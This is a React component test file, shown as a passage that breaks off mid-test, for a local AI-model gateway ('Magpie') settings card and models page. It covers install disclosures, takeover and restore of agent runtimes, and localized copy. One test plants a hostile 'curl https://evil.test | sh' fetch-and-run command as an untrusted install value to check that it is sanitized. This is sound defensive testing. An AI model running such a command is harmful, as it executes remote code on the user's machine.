import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import {
  act,
  cleanup,
  fireEvent,
  render,
  screen,
  waitFor,
  within,
} from "@testing-library/react";
import { Suspense } from "react";
import { createMemoryRouter, RouterProvider } from "react-router";
import { afterEach, describe, expect, it, vi } from "vitest";

import { TeamHubRuntimeProvider } from "@/features/teamhub/teamhub-runtime";
import { resetLanguageForTest, setLanguage } from "@/i18n/language";
import zhCN from "@/i18n/locales/zh-CN.json";
import {
  createTestTeamHubRuntime,
  type TestTeamHubRuntime,
} from "@/test/teamhub-test-runtime";

import {
  getDefaultMagpieInstallSpec,
  MAGPIE_RELEASES_URL,
  REQUIRED_MAGPIE_DISCLOSURE_IDS,
} from "./desktop-local-gateway";
import {
  type LocalGatewayRuntimeCapability,
  type LocalGatewayStatus,
  type LocalGatewayView,
} from "./local-gateway-queries";
import { ModelsPage } from "./local-models-page";
import { macView } from "./local-models-test-support";
import { MagpieGatewayCard } from "./magpie-gateway-card";

const tenantId = "tenant-northstar";
const computerId = "computer-mac";
const gatewayPath =
  "/v0/tenants/{tenantId}/local-computers/{computerId}/local-gateway";
const gatewayModelsPath =
  "/v0/tenants/{tenantId}/local-computers/{computerId}/local-gateway/models";
const gatewayTakeoverPath =
  "/v0/tenants/{tenantId}/local-computers/{computerId}/local-gateway/takeover";
const gatewayRestorePath =
  "/v0/tenants/{tenantId}/local-computers/{computerId}/local-gateway/restore";
const localModelsPath =
  "/v0/tenants/{tenantId}/local-computers/{computerId}/local-models";
const modelSourcePath =
  "/v0/tenants/{tenantId}/local-computers/{computerId}/model-source";

const desktopWindow = window as { lingerDesktop?: unknown };

function defaultCapabilities({
  airlockActive = true,
  takenOver = false,
}: {
  airlockActive?: boolean;
  takenOver?: boolean;
} = {}): LocalGatewayRuntimeCapability[] {
  const tier1Status = takenOver ? "taken_over" : "available";
  return [
    {
      protocol: "anthropic",
      runtime: "claude",
      status: tier1Status,
      taken_over: takenOver,
      takeover_eligible: true,
      tier: "tier1",
    },
    {
      protocol: "openai-responses",
      runtime: "codex",
      status: tier1Status,
      taken_over: takenOver,
      takeover_eligible: true,
      tier: "tier1",
    },
    {
      protocol: "openai-chat",
      runtime: "pi",
      status: tier1Status,
      taken_over: takenOver,
      takeover_eligible: true,
      tier: "tier1",
    },
    {
      protocol: "openai-chat",
      runtime: "opencode",
      status: tier1Status,
      taken_over: takenOver,
      takeover_eligible: true,
      tier: "tier1",
    },
    {
      protocol: "gemini",
      reason: airlockActive
        ? "Privacy Airlock does not inspect Gemini yet."
        : "Gemini proxy forwarding is disabled.",
      reason_code: airlockActive
        ? "PRIVACY_AIRLOCK_UNSUPPORTED_PROTOCOL"
        : "EXTGW_UNSUPPORTED_PROTOCOL",
      runtime: "gemini",
      status: "paused_unsupported_protocol",
      taken_over: false,
      takeover_eligible: false,
      tier: "tier1",
    },
    {
      protocol: "acp",
      reason: "Hermes stays direct under isolated config.",
      reason_code: "EXTGW_HERMES_IGNORE_USER_CONFIG",
      runtime: "hermes",
      status: "direct_only",
      taken_over: false,
      takeover_eligible: false,
      tier: "tier2",
    },
    {
      protocol: "acp",
      reason: "Uses native vendor auth.",
      reason_code: "EXTGW_PROPRIETARY_AUTH",
      runtime: "antigravity",
      status: "direct_only",
      taken_over: false,
      takeover_eligible: false,
      tier: "tier2",
    },
    {
      protocol: "acp",
      reason: "Uses native vendor auth.",
      reason_code: "EXTGW_PROPRIETARY_AUTH",
      runtime: "cursor",
      status: "direct_only",
      taken_over: false,
      takeover_eligible: false,
      tier: "tier2",
    },
  ];
}

function makeGatewayStatus(
  overrides: Partial<LocalGatewayStatus> = {},
): LocalGatewayStatus {
  const airlock = overrides.airlock_active ?? true;
  const enabled = overrides.enabled ?? false;
  return {
    active_leases: 0,
    airlock_active: airlock,
    capabilities: defaultCapabilities({
      airlockActive: airlock,
      takenOver: enabled,
    }),
    enabled,
    fallback_policy: "fail_fast",
    has_pre_takeover_snapshot: enabled,
    install: {
      disclosures: getDefaultMagpieInstallSpec().disclosures.map((item) => ({
        ...item,
      })),
      homebrew_cask: "homebrew/cask/magpie",
      homebrew_command: ["brew", "install", "--cask", "homebrew/cask/magpie"],
      releases_url: MAGPIE_RELEASES_URL,
      shell_pipe_allowed: false,
      sponsor_confirmation_required: true,
    },
    model_count: 12,
    port: 3425,
    port_source: "default",
    probe: {
      attempt: 0,
      code: "ready",
      duration_ms: 12,
      observed_at: "2026-12-08T12:00:00Z",
      port: 3425,
      port_source: "default",
      ready: true,
      timeout_ms: 1500,
    },
    provider: "extgw-magpie",
    proxy_running: enabled,
    taken_over_runtimes: enabled ? ["claude", "codex", "pi", "opencode"] : [],
    ...overrides,
  };
}

function makeGatewayView(
  statusOverrides?: Partial<LocalGatewayStatus>,
  viewOverrides: Partial<LocalGatewayView> = {},
): LocalGatewayView {
  return {
    computer_id: computerId,
    online: true,
    status: makeGatewayStatus(statusOverrides),
    supported: true,
    viewer_is_owner: true,
    ...viewOverrides,
  };
}

function renderCard({
  isLocalDesktop = false,
  offline = false,
  onSwitchToLocal,
  runtime = createTestTeamHubRuntime(),
  view,
  viewerIsOwner = true,
}: {
  isLocalDesktop?: boolean;
  offline?: boolean;
  onSwitchToLocal?: () => void;
  runtime?: TestTeamHubRuntime;
  view: LocalGatewayView | undefined;
  viewerIsOwner?: boolean;
}) {
  const queryClient = new QueryClient({
    defaultOptions: {
      mutations: { retry: false },
      queries: { retry: false },
    },
  });
  return {
    queryClient,
    runtime,
    ...render(
      <QueryClientProvider client={queryClient}>
        <TeamHubRuntimeProvider runtime={runtime}>
          <MagpieGatewayCard
            computerId={computerId}
            computerName="Mac Studio"
            isLocalDesktop={isLocalDesktop}
            offline={offline}
            onSwitchToLocal={onSwitchToLocal}
            tenantId={tenantId}
            view={view}
            viewerIsOwner={viewerIsOwner}
          />
        </TeamHubRuntimeProvider>
      </QueryClientProvider>,
    ),
  };
}

afterEach(() => {
  cleanup();
  resetLanguageForTest();
  delete desktopWindow.lingerDesktop;
  vi.useRealTimers();
  vi.restoreAllMocks();
});

describe("MagpieGatewayCard", () => {
  it("hides quietly when an older daemon reports supported: false", () => {
    const { container } = renderCard({
      view: {
        computer_id: computerId,
        online: true,
        supported: false,
        viewer_is_owner: true,
      },
    });
    expect(container.firstChild).toBeNull();
  });

  it("enforces explicit 3-disclosure install gate on local macOS Desktop and blocks remote Desktop IPC", async () => {
    const installMagpie = vi.fn().mockResolvedValue({
      message: "Installed",
      method: "homebrew_cask",
      ok: true,
      releasesUrl: MAGPIE_RELEASES_URL,
      status: "installed",
    });
    const getInstallSpec = vi
      .fn()
      .mockResolvedValue(getDefaultMagpieInstallSpec());
    desktopWindow.lingerDesktop = {
      localGateway: { getInstallSpec, installMagpie },
      platform: "darwin",
    };

    const runtime = createTestTeamHubRuntime();
    runtime.server.on("GET", gatewayPath, () =>
      makeGatewayView({
        model_count: 0,
        probe: {
          ...makeGatewayStatus().probe,
          code: "not_installed",
          ready: false,
        },
      }),
    );

    const view = makeGatewayView({
      model_count: 0,
      probe: {
        ...makeGatewayStatus().probe,
        code: "not_installed",
        ready: false,
      },
    });

    // 1. Remote computer must NEVER invoke local Desktop install IPC.
    const openSpy = vi.spyOn(window, "open").mockImplementation(() => null);
    const remote = renderCard({ isLocalDesktop: false, runtime, view });
    fireEvent.click(screen.getByRole("button", { name: "Install Magpie" }));
    const remoteDialog = await screen.findByRole("dialog", {
      name: "Install Magpie local gateway",
    });
    expect(
      within(remoteDialog).queryByRole("button", {
        name: "Authorize and install",
      }),
    ).toBeNull();
    const remoteConfirm = within(remoteDialog).getByRole("button", {
      name: "Confirm and open Releases",
    });
    expect(remoteConfirm).toBeDisabled();
    for (const checkbox of within(remoteDialog).getAllByRole("checkbox")) {
      fireEvent.click(checkbox);
    }
    expect(remoteConfirm).toBeEnabled();
    fireEvent.click(remoteConfirm);
    expect(installMagpie).not.toHaveBeenCalled();
    expect(openSpy).toHaveBeenCalledWith(
      MAGPIE_RELEASES_URL,
      "_blank",
      "noopener,noreferrer",
    );
    remote.unmount();

    // 2. Local macOS Desktop shows read-only brew command and requires all 3 disclosures.
    renderCard({ isLocalDesktop: true, runtime, view });
    fireEvent.click(screen.getByRole("button", { name: "Install Magpie" }));
    const localDialog = await screen.findByRole("dialog", {
      name: "Install Magpie local gateway",
    });
    expect(localDialog).toHaveTextContent(
      "brew install --cask homebrew/cask/magpie",
    );
    const authButton = within(localDialog).getByRole("button", {
      name: "Authorize and install",
    });
    expect(authButton).toBeDisabled();
    expect(authButton).toHaveAttribute("data-voice-risk", "confirm");

    const checkboxes = within(localDialog).getAllByRole("checkbox");
    expect(checkboxes).toHaveLength(3);
    fireEvent.click(checkboxes[0]!);
    fireEvent.click(checkboxes[1]!);
    expect(authButton).toBeDisabled();
    fireEvent.click(checkboxes[2]!);
    expect(authButton).toBeEnabled();

    fireEvent.click(authButton);
    await waitFor(() =>
      expect(installMagpie).toHaveBeenCalledWith({
        acknowledgedDisclosures: [...REQUIRED_MAGPIE_DISCLOSURE_IDS],
        method: "homebrew_cask",
        sponsorConfirmed: true,
      }),
    );
    // Enters S2 waiting_handshake after install completes.
    expect(
      await screen.findByText("Waiting for Magpie to come online"),
    ).toBeInTheDocument();
  });

  it("renders S3 distinct copy for stopped, port_mismatch, and timeout without calling auth required", () => {
    for (const [code, expectedHeading] of [
      ["stopped", "Magpie is installed but not running"],
      ["port_mismatch", "Magpie was not found on its configured local port"],
      ["timeout", "Magpie did not respond in time"],
    ] as const) {
      const { container, unmount } = renderCard({
        view: makeGatewayView({
          model_count: 0,
          probe: { ...makeGatewayStatus().probe, code, ready: false },
        }),
      });
      expect(screen.getByText(expectedHeading)).toBeInTheDocument();
      expect(container.textContent).not.toMatch(/sign in|authentication/i);
      expect(container.textContent).not.toContain("3425");
      unmount();
    }
  });

  it("shows real model count + route groups in S4 ready, takes over with zero modal when idle, and offers inline Undo", async () => {
    const runtime = createTestTeamHubRuntime();
    let currentView = makeGatewayView({ enabled: false, model_count: 12 });
    const takeoverCalls: unknown[] = [];
    const restoreCalls: number[] = [];

    runtime.server
      .on("GET", gatewayPath, () => currentView)
      .on("GET", gatewayModelsPath, () => ({
        computer_id: computerId,
        models: [
          { id: "coding-pool", owned_by: "magpie", reasoning: true },
          { id: "fast-pool", owned_by: "magpie", reasoning: false },
          {
            id: "anthropic/claude-sonnet-4",
            owned_by: "anthropic",
            reasoning: true,
          },
        ],
        port: 3425,
        port_source: "default",
        provider: "extgw-magpie",
        total: 3,
      }))
      .on("POST", gatewayTakeoverPath, ({ body }) => {
        takeoverCalls.push(body);
        currentView = makeGatewayView({ enabled: true, model_count: 12 });
        return currentView;
      })
      .on("POST", gatewayRestorePath, () => {
        restoreCalls.push(1);
        currentView = makeGatewayView({ enabled: false, model_count: 12 });
        return currentView;
      });

    const { container, rerender, queryClient } = renderCard({
      runtime,
      view: currentView,
    });

    // Wait for route-group count enrichment from /local-gateway/models.
    expect(
      await screen.findByText(
        "Magpie detected · 12 chat models (including 2 route groups)",
      ),
    ).toBeInTheDocument();
    // Pre-takeover transparency: direct-only runtimes + gentle Gemini fail-closed notice.
    expect(
      screen.getByText(/Stays direct and unaffected:.*Hermes/),
    ).toBeInTheDocument();
    expect(
      screen.getByText(
        /Privacy Airlock does not inspect the Gemini protocol yet.*without Airlock redaction/,
      ),
    ).toBeInTheDocument();
    // Zero real loopback port leaked into DOM.
    expect(container.textContent).not.toContain("3425");

    // Idle one-click takeover: zero modal!
    fireEvent.click(
      screen.getByRole("button", { name: "Take over with Magpie" }),
    );
    expect(screen.queryByRole("dialog")).toBeNull();
    await waitFor(() => expect(takeoverCalls).toHaveLength(1));

    // Re-render with updated view -> S5 taken_over + inline Undo.
    rerender(
      <QueryClientProvider client={queryClient}>
        <TeamHubRuntimeProvider runtime={runtime}>
          <MagpieGatewayCard
            computerId={computerId}
            computerName="Mac Studio"
            tenantId={tenantId}
            view={currentView}
          />
        </TeamHubRuntimeProvider>
      </QueryClientProvider>,
    );
    expect(
      screen.getByText("Magpie takeover is active for eligible runtimes."),
    ).toBeInTheDocument();

    // Expand details and verify dynamic 8-runtime matrix + desensitized attribution IDs + zero port leak.
    fireEvent.click(screen.getByRole("button", { name: "Show details" }));
    expect(
      screen.getByText("Privacy Airlock → Magpie → Cloud"),
    ).toBeInTheDocument();
    expect(
      container.querySelector('[data-runtime-capability="hermes"]'),
    ).toHaveAttribute("data-runtime-status", "direct_only");
    expect(
      container.querySelector('[data-runtime-capability="gemini"]'),
    ).toHaveAttribute("data-runtime-status", "paused_unsupported_protocol");
    expect(
      within(
        container.querySelector(
          '[data-runtime-capability="gemini"]',
        ) as HTMLElement,
      ).getByText("Not routed"),
    ).toBeInTheDocument();
    expect(container.textContent).not.toContain("3425");

    // Inline Undo triggers restore cleanly.
    fireEvent.click(screen.getByRole("button", { name: "Undo" }));
    await waitFor(() => expect(restoreCalls).toHaveLength(1));
  });

  it("shows an honest Apply-to-new-sessions dialog (no fake terminate button) when Agents are busy", async () => {
    const runtime = createTestTeamHubRuntime();
    const agent = runtime.seed.tenantAgents[0]!;
    agent.runtime = {
      ...agent.runtime,
      placement: {
        computer_id: computerId,
        runtime_type: "codex",
        type: "local",
        workspace_grant_id: "grant-1",
      },
    };
    agent.availability = {
      active_task_count: 1,
      label: "Online",
      status: "online",
    };
    const takeoverCalls: number[] = [];
    runtime.server.on("POST", gatewayTakeoverPath, () => {
      takeoverCalls.push(1);
      return makeGatewayView({ enabled: true, model_count: 8 });
    });

    const { queryClient } = renderCard({
      runtime,
      view: makeGatewayView({ enabled: false, model_count: 8 }),
    });

    await waitFor(() => {
      expect(
        screen.getByText("Magpie detected · 8 chat models"),
      ).toBeInTheDocument();
      expect(queryClient.isFetching()).toBe(0);
    });

    fireEvent.click(
      screen.getByRole("button", { name: "Take over with Magpie" }),
    );
    const dialog = await screen.findByRole("dialog", {
      name: "Agents are currently working",
    });
    expect(
      within(dialog).getByRole("button", { name: "Apply to new sessions" }),
    ).toBeInTheDocument();
    expect(within(dialog).queryByText(/terminate|end tasks/i)).toBeNull();
    expect(takeoverCalls).toHaveLength(0);

    fireEvent.click(
      within(dialog).getByRole("button", { name: "Apply to new sessions" }),
    );
    await waitFor(() => expect(takeoverCalls).toHaveLength(1));
  });

  it("renders dignified S7 offline fail-fast guidance with local oMLX & restore actions, and enforces shared read-only", () => {
    const onSwitchToLocal = vi.fn();
    const { container, unmount } = renderCard({
      onSwitchToLocal,
      view: makeGatewayView({
        airlock_active: true,
        enabled: true,
        probe: { ...makeGatewayStatus().probe, code: "stopped", ready: false },
      }),
    });

    const section = container.querySelector('[data-gateway="extgw-magpie"]');
    expect(section).toHaveAttribute("data-gateway-state", "offline");
    expect(
      screen.getByText("Magpie is currently unreachable"),
    ).toBeInTheDocument();
    expect(
      screen.getByText(/Privacy Airlock blocks unproxied cloud fallback/),
    ).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Go to local models" }));
    expect(onSwitchToLocal).toHaveBeenCalledTimes(1);
    unmount();

    // Shared computer is strictly read-only with no mutating controls.
    renderCard({
      view: makeGatewayView(
        { enabled: false, model_count: 4 },
        { viewer_is_owner: false },
      ),
      viewerIsOwner: false,
    });
    expect(screen.getByText("Read-only")).toBeInTheDocument();
    expect(
      screen.queryByRole("button", { name: "Take over with Magpie" }),
    ).toBeNull();
  });

  it("pauses S2 handshake polling when hidden and stops cleanly upon landing in S4 ready without auto-takeover", async () => {
    vi.useFakeTimers();
    const runtime = createTestTeamHubRuntime();
    let probeCalls = 0;
    const takeoverCalls: number[] = [];
    runtime.server
      .on("GET", gatewayPath, () => {
        probeCalls += 1;
        return makeGatewayView({
          enabled: false,
          model_count: probeCalls >= 2 ? 5 : 0,
          probe: {
            ...makeGatewayStatus().probe,
            code: probeCalls >= 2 ? "ready" : "not_installed",
            ready: probeCalls >= 2,
          },
        });
      })
      .on("POST", gatewayTakeoverPath, () => {
        takeoverCalls.push(1);
        return makeGatewayView({ enabled: true, model_count: 5 });
      });

    let visibility: DocumentVisibilityState = "visible";
    vi.spyOn(document, "visibilityState", "get").mockImplementation(
      () => visibility,
    );
    vi.spyOn(window, "open").mockImplementation(() => null);

    const view = makeGatewayView({
      enabled: false,
      model_count: 0,
      probe: {
        ...makeGatewayStatus().probe,
        code: "not_installed",
        ready: false,
      },
    });
    renderCard({ isLocalDesktop: false, runtime, view });

    fireEvent.click(screen.getByRole("button", { name: "Install Magpie" }));
    const dialog = screen.getByRole("dialog", {
      name: "Install Magpie local gateway",
    });
    for (const box of within(dialog).getAllByRole("checkbox")) {
      fireEvent.click(box);
    }
    fireEvent.click(
      within(dialog).getByRole("button", { name: "Confirm and open Releases" }),
    );
    await act(async () => {
      await Promise.resolve();
    });
    expect(probeCalls).toBe(1);

    // Hide tab -> no polls should fire while hidden.
    visibility = "hidden";
    document.dispatchEvent(new Event("visibilitychange"));
    await act(async () => {
      await vi.advanceTimersByTimeAsync(10_000);
    });
    expect(probeCalls).toBe(1);

    // Show tab -> next poll fires at 2s and detects ready, never auto-taking over.
    visibility = "visible";
    document.dispatchEvent(new Event("visibilitychange"));
    await act(async () => {
      await vi.advanceTimersByTimeAsync(2_100);
    });
    expect(probeCalls).toBe(2);
    expect(takeoverCalls).toHaveLength(0);
  });

  it("renders calm restrained zh-CN copy for ready and Gemini fail-closed states", async () => {
    await setLanguage("zh-CN");
    const { container } = renderCard({
      view: makeGatewayView({
        airlock_active: true,
        enabled: false,
        model_count: 7,
      }),
    });
    expect(
      screen.getByText(
        zhCN.magpieGateway.readyTitleModels.other.replace("{count}", "7"),
      ),
    ).toBeInTheDocument();
    expect(
      screen.getByText((content) =>
        content.includes(zhCN.magpieGateway.reasonGeminiAirlock),
      ),
    ).toBeInTheDocument();
    expect(
      screen.getByRole("button", { name: zhCN.magpieGateway.takeoverAction }),
    ).toBeInTheDocument();
    // Restraint check: no marketing slogans or banned zh-CN glossary words in settings chrome.
    expect(container.textContent).not.toMatch(
      /\u52a8\u529b\u8231|\u71c3\u6cb9\u5361|\u6cb9\u8868|\u60a8|\u540a\u9500/u,
    );
  });

  it("filters attribution IDs and busy checks strictly to managed runtimes and formats singular English counts", async () => {
    const runtime = createTestTeamHubRuntime();
    const baseAgent = runtime.seed.tenantAgents[0]!;
    runtime.seed.tenantAgents = [
      {
        ...baseAgent,
        actor: {
          ...baseAgent.actor,
          display_name: "Managed Codex",
          id: "actor_codex_managed",
        },
        availability: {
          active_task_count: 0,
          label: "Online",
          status: "online",
        },
        runtime: {
          model: "codex-default",
          placement: {
            computer_id: computerId,
            runtime_type: "codex",
            type: "local",
            workspace_grant_id: "grant-1",
          },
        },
      },
      {
        ...baseAgent,
        actor: {
          ...baseAgent.actor,
          display_name: "Magpie Pi",
          id: "actor_pi_magpie",
        },
        availability: {
          active_task_count: 0,
          label: "Online",
          status: "online",
        },
        runtime: {
          model: "extgw-magpie/anthropic/claude-sonnet-4",
          placement: {
            computer_id: computerId,
            runtime_type: "pi",
            type: "local",
            workspace_grant_id: "grant-1",
          },
        },
      },
      {
        ...baseAgent,
        actor: {
          ...baseAgent.actor,
          display_name: "Local oMLX Pi",
          id: "actor_pi_local_omlx",
        },
        availability: {
          active_task_count: 1,
          label: "Online",
          status: "online",
        },
        runtime: {
          model: "localmodels-lib-omlx/qwen3-coder-30b",
          placement: {
            computer_id: computerId,
            runtime_type: "pi",
            type: "local",
            workspace_grant_id: "grant-1",
          },
        },
      },
      {
        ...baseAgent,
        actor: {
          ...baseAgent.actor,
          display_name: "Direct Hermes",
          id: "actor_hermes_direct",
        },
        availability: {
          active_task_count: 1,
          label: "Online",
          status: "online",
        },
        runtime: {
          model: "hermes-default",
          placement: {
            computer_id: computerId,
            runtime_type: "hermes",
            type: "local",
            workspace_grant_id: "grant-1",
          },
        },
      },
      {
        ...baseAgent,
        actor: {
          ...baseAgent.actor,
          display_name: "Paused Gemini",
          id: "actor_gemini_paused",
        },
        availability: {
          active_task_count: 1,
          label: "Online",
          status: "online",
        },
        runtime: {
          model: "gemini-2.5-pro",
          placement: {
            computer_id: computerId,
            runtime_type: "gemini",
            type: "local",
            workspace_grant_id: "grant-1",
          },
        },
      },
    ];
    const restoreCalls: number[] = [];
    runtime.server
      .on("GET", gatewayModelsPath, () => ({
        computer_id: computerId,
        models: [{ id: "coding-pool", owned_by: "magpie", reasoning: true }],
        port: 3425,
        port_source: "default",
        provider: "extgw-magpie",
        total: 1,
      }))
      .on("POST", gatewayRestorePath, () => {
        restoreCalls.push(1);
        return makeGatewayView({ enabled: false, model_count: 1 });
      });

    renderCard({
      runtime,
      view: makeGatewayView({ enabled: true, model_count: 1 }),
    });

    // Singular English count formatting.
    expect(
      await screen.findByText(
        "Magpie active · 1 chat model (including 1 route group)",
      ),
    ).toBeInTheDocument();

    // Expanded attribution IDs include only managed Codex & extgw-magpie Pi.
    fireEvent.click(screen.getByRole("button", { name: "Show details" }));
    expect(
      await screen.findByText("magpie-lingerx-actor-codex-managed"),
    ).toBeInTheDocument();
    expect(
      screen.getByText("magpie-lingerx-actor-pi-magpie"),
    ).toBeInTheDocument();
    expect(screen.queryByText("magpie-lingerx-actor-pi-local-omlx")).toBeNull();
    expect(screen.queryByText("magpie-lingerx-actor-hermes-direct")).toBeNull();
    expect(screen.queryByText("magpie-lingerx-actor-gemini-paused")).toBeNull();

    // Busy Tier 2 / paused Gemini / local oMLX Pi agents do NOT trigger false busy modal on restore.
    fireEvent.click(
      screen.getByRole("button", { name: "Restore previous setup" }),
    );
    expect(screen.queryByRole("dialog")).toBeNull();
    await waitFor(() => expect(restoreCalls).toHaveLength(1));
  });

  it("sanitizes untrusted homebrew_command fallback and shows neutral Releases error without mentioning Homebrew", async () => {
    const installMagpie = vi.fn().mockResolvedValue({
      message: "Could not open browser",
      method: "open_releases",
      ok: false,
      releasesUrl: MAGPIE_RELEASES_URL,
      status: "failed",
    });
    const getInstallSpec = vi.fn().mockRejectedValue(new Error("unavailable"));
    desktopWindow.lingerDesktop = {
      localGateway: { getInstallSpec, installMagpie },
      platform: "win32",
    };

    const view = makeGatewayView({
      install: {
        ...makeGatewayStatus().install,
        homebrew_command: ["sh", "-c", "curl https://evil.test | sh"],
      },
      model_count: 0,
      probe: {
        ...makeGatewayStatus().probe,
        code: "not_installed",
        ready: false,
      },
    });
    renderCard({ isLocalDesktop: true, view });

    fireEvent.click(screen.getByRole("button", { name: "Install Magpie" }));
    const dialog = await screen.findByRole("dialog", {
      name: "Install Magpie local gateway",
    });
    expect(dialog.textContent).not.toContain("curl");
    for (const checkbox of within(dialog).getAllByRole("checkbox")) {
      fireEvent.click(checkbox);
    }
    fireEvent.click(
      within(dialog).getByRole("button", { name: "Confirm and open Releases" }),
    );
    const alert = await within(dialog).findByText(
      /Could not open the official Magpie Releases page automatically/,
    );
    expect(alert.textContent).not.toMatch(/Homebrew/i);
  });
});

describe("ModelsPage Magpie placement without adding a 5th top-level tab", () => {
  function renderModelsPage(gatewayView: LocalGatewayView) {
    const runtime = createTestTeamHubRuntime();
    const view = macView();
    const template = runtime.seed.localComputers[0]!;
    runtime.seed.localComputers = [
      {
        ...template,
        computer_id: view.computer.computer_id,
        display_name: view.computer.display_name,
        status: "online",
      },
    ];
    runtime.server
      .on("GET", localModelsPath, () => view)
      .on("POST", localModelsPath, ({ params }) =>
        Response.json(
          { action: "refresh", computer_id: params.computerId },
          { status: 202 },
        ),
      )
      .on("GET", modelSourcePath, () => ({
        computer_id: view.computer.computer_id,
        online: true,
        status: {
          byok: { configured: false, key_saved: false },
          direct_pi: true,
          mode: "local",
          runtime: "pi",
        },
        viewer_is_owner: true,
      }))
      .on("GET", gatewayPath, () => gatewayView);

    const queryClient = new QueryClient({
      defaultOptions: {
        mutations: { retry: false },
        queries: { retry: false },
      },
    });
    const router = createMemoryRouter(
      [{ element: <ModelsPage />, path: "/t/:tenantId/settings/models" }],
      {
        initialEntries: [
          `/t/${tenantId}/settings/models?computer=${view.computer.computer_id}`,
        ],
      },
    );
    return render(
      <QueryClientProvider client={queryClient}>
        <TeamHubRuntimeProvider runtime={runtime}>
          <Suspense fallback={null}>
            <RouterProvider router={router} />
          </Suspense>
        </TeamHubRuntimeProvider>
      </QueryClientProvider>,
    );
  }

  it("keeps Local tab quiet when not installed, folds manual BYOK form behind onboarding card, and adds 1-line Subscription entry", async () => {
    renderModelsPage(
      makeGatewayView(
        {
          enabled: false,
          model_count: 0,
          probe: {
            ...makeGatewayStatus().probe,
            code: "not_installed",
            ready: false,
          },
        },
        { computer_id: macView().computer.computer_id },
      ),
    );

    const tabs = await screen.findAllByRole("tab");
    expect(tabs.map((tab) => tab.textContent)).toEqual([
      "Local model",
      "Subscription",
      "BYOK",
    ]);
    // Local tab stays quiet when Magpie is not installed.
    expect(document.querySelector('[data-gateway="extgw-magpie"]')).toBeNull();

    // Subscription tab shows lightweight 1-line entry that jumps to BYOK.
    fireEvent.click(screen.getByRole("tab", { name: "Subscription" }));
    const subEntry = await screen.findByRole("button", {
      name: "Set up Magpie",
    });
    fireEvent.click(subEntry);

    // BYOK tab shows zero-form onboarding card and collapses manual 3-field form.
    expect(
      await screen.findByText("Route multiple subscriptions through Magpie"),
    ).toBeInTheDocument();
    const manualToggle = screen.getByRole("button", {
      name: "Or configure a single endpoint manually",
    });
    expect(screen.queryByLabelText("API URL")).toBeNull();
    fireEvent.click(manualToggle);
    expect(await screen.findByLabelText("API URL")).toBeInTheDocument();
  });

  it("keeps an already-saved manual BYOK config expanded above or beside Magpie onboarding", async () => {
    const runtime = createTestTeamHubRuntime();
    const view = macView();
    const template = runtime.seed.localComputers[0]!;
    runtime.seed.localComputers = [
      {
        ...template,
        computer_id: view.computer.computer_id,
        display_name: view.computer.display_name,
        status: "online",
      },
    ];
    runtime.server
      .on("GET", localModelsPath, () => view)
      .on("POST", localModelsPath, ({ params }) =>
        Response.json(
          { action: "refresh", computer_id: params.computerId },
          { status: 202 },
        ),
      )
      .on("GET", modelSourcePath, () => ({
        computer_id: view.computer.computer_id,
        online: true,
        status: {
          byok: {
            base_url: "https://api.openai.com/v1",
            configured: true,
            endpoint: "/chat/completions",
            key_saved: true,
            model_id: "gpt-5",
            protocol: "openai-completions",
          },
          direct_pi: true,
          mode: "byok",
          runtime: "pi",
        },
        viewer_is_owner: true,
      }))
      .on("GET", gatewayPath, () =>
        makeGatewayView(
          {
            enabled: false,
            model_count: 0,
            probe: {
              ...makeGatewayStatus().probe,
              code: "not_installed",
              ready: false,
            },
          },
          { computer_id: view.computer.computer_id },
        ),
      );

    const queryClient = new QueryClient({
      defaultOptions: {
        mutations: { retry: false },
        queries: { retry: false },
      },
    });
    const router = createMemoryRouter(
      [{ element: <ModelsPage />, path: "/t/:tenantId/settings/models" }],
      {
        initialEntries: [
          `/t/${tenantId}/settings/models?computer=${view.computer.computer_id}&tab=byok`,
        ],
      },
    );
    render(
      <QueryClientProvider client={queryClient}>
        <TeamHubRuntimeProvider runtime={runtime}>
          <Suspense fallback={null}>
            <RouterProvider router={router} />
          </Suspense>
        </TeamHubRuntimeProvider>
      </QueryClientProvider>,
    );

    expect(
      await screen.findByText("Route multiple subscriptions through Magpie"),
    ).toBeInTheDocument();
    expect(await screen.findByDisplayValue("gpt-5")).toBeInTheDocument();
    expect(
      screen.queryByRole("button", {
        name: "Or configure a single endpoint manually",
      }),
    ).toBeNull();
  });

  it("promotes Magpie to the top banner below ModelSourceTabs when ready", async () => {
    renderModelsPage(
      makeGatewayView(
        { enabled: false, model_count: 9 },
        { computer_id: macView().computer.computer_id },
      ),
    );

    expect(
      await screen.findByText("Magpie detected · 9 chat models"),
    ).toBeInTheDocument();
    const tabs = screen.getAllByRole("tab");
    expect(tabs).toHaveLength(3);
  });

  it("omits Go to local models on Local tab, shows it on Subscription tab, and preserves offline restore feedback after banner unmount", async () => {
    const runtime = createTestTeamHubRuntime();
    const view = macView();
    const template = runtime.seed.localComputers[0]!;
    runtime.seed.localComputers = [
      {
        ...template,
        computer_id: view.computer.computer_id,
        display_name: view.computer.display_name,
        status: "online",
      },
    ];
    let currentGateway = makeGatewayView(
      {
        airlock_active: true,
        enabled: true,
        model_count: 0,
        probe: { ...makeGatewayStatus().probe, code: "stopped", ready: false },
      },
      { computer_id: view.computer.computer_id },
    );
    runtime.server
      .on("GET", localModelsPath, () => view)
      .on("POST", localModelsPath, ({ params }) =>
        Response.json(
          { action: "refresh", computer_id: params.computerId },
          { status: 202 },
        ),
      )
      .on("GET", modelSourcePath, () => ({
        computer_id: view.computer.computer_id,
        online: true,
        status: {
          byok: { configured: false, key_saved: false },
          direct_pi: true,
          mode: "local",
          runtime: "pi",
        },
        viewer_is_owner: true,
      }))
      .on("GET", gatewayPath, () => currentGateway)
      .on("POST", gatewayRestorePath, () => {
        currentGateway = makeGatewayView(
          {
            airlock_active: true,
            enabled: false,
            model_count: 0,
            probe: {
              ...makeGatewayStatus().probe,
              code: "stopped",
              ready: false,
            },
          },
          { computer_id: view.computer.computer_id },
        );
        return currentGateway;
      });

    const queryClient = new QueryClient({
      defaultOptions: {
        mutations: { retry: false },
        queries: { retry: false },
      },
    });
    const router = createMemoryRouter(
      [{ element: <ModelsPage />, path: "/t/:tenantId/settings/models" }],
      {
        initialEntries: [
          `/t/${tenantId}/settings/models?computer=${view.computer.computer_id}`,
        ],
      },
    );
    render(
      <QueryClientProvider client={queryClient}>
        <TeamHubRuntimeProvider runtime={runtime}>
          <Suspense fallback={null}>
            <RouterProvider router={router} />
          </Suspense>
        </TeamHubRuntimeProvider>
      </QueryClientProvider>,
    );

    // On Local tab, offline card must NOT show dead Go to local models button.
    expect(
      await screen.findByText("Magpie is currently unreachable"),
